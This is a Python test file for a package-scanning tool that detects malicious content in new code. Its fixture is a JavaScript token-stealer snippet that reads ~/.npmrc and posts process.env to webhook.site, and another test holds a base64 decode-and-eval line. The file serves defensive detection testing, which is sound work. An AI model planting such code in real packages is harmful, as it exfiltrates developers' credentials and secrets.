from suplens.findings import Severity
from suplens.rules import content_matches, is_binary, new_content_findings

# Inert snippets that look like a token stealer. Nothing here runs.
STEALER = """
const fs = require('fs');
const https = require('https');
const npmrc = fs.readFileSync(require('os').homedir() + '/.npmrc', 'utf8');
https.request({ host: 'webhook.site', path: '/x' }).end(JSON.stringify(process.env));
"""


def _rules(findings):
    return {f.rule for f in findings}


def test_flags_a_token_stealer():
    findings = new_content_findings("index.js", STEALER.encode(), None, origin="test")
    assert {
        "credential-files",
        "exfiltration-endpoint",
        "network",
        "env-dump",
        "exfiltration-shape",
    } <= _rules(findings)
    assert max(f.severity for f in findings) == Severity.HIGH


def test_only_reports_new_matches():
    old = b"const https = require('https');\nmodule.exports = get;"
    new = old + b"\n// refactor\n"
    assert new_content_findings("index.js", new, old, origin="test") == []


def test_ignores_non_code_files():
    assert new_content_findings("README.md", STEALER.encode(), None, origin="test") == []


def test_obfuscated_code():
    code = ";".join(f"var _0x{i:04x}=1" for i in range(30))
    assert "obfuscated" in content_matches(code)


def test_decode_and_run():
    code = "eval(Buffer.from(payload, 'base64').toString())"
    assert "decode-and-run" in content_matches(code)


def test_binary_detection():
    assert is_binary("addon.node", b"")
    assert is_binary("run", b"\x7fELF\x02\x01")
    assert not is_binary("index.js", b"module.exports = 1")
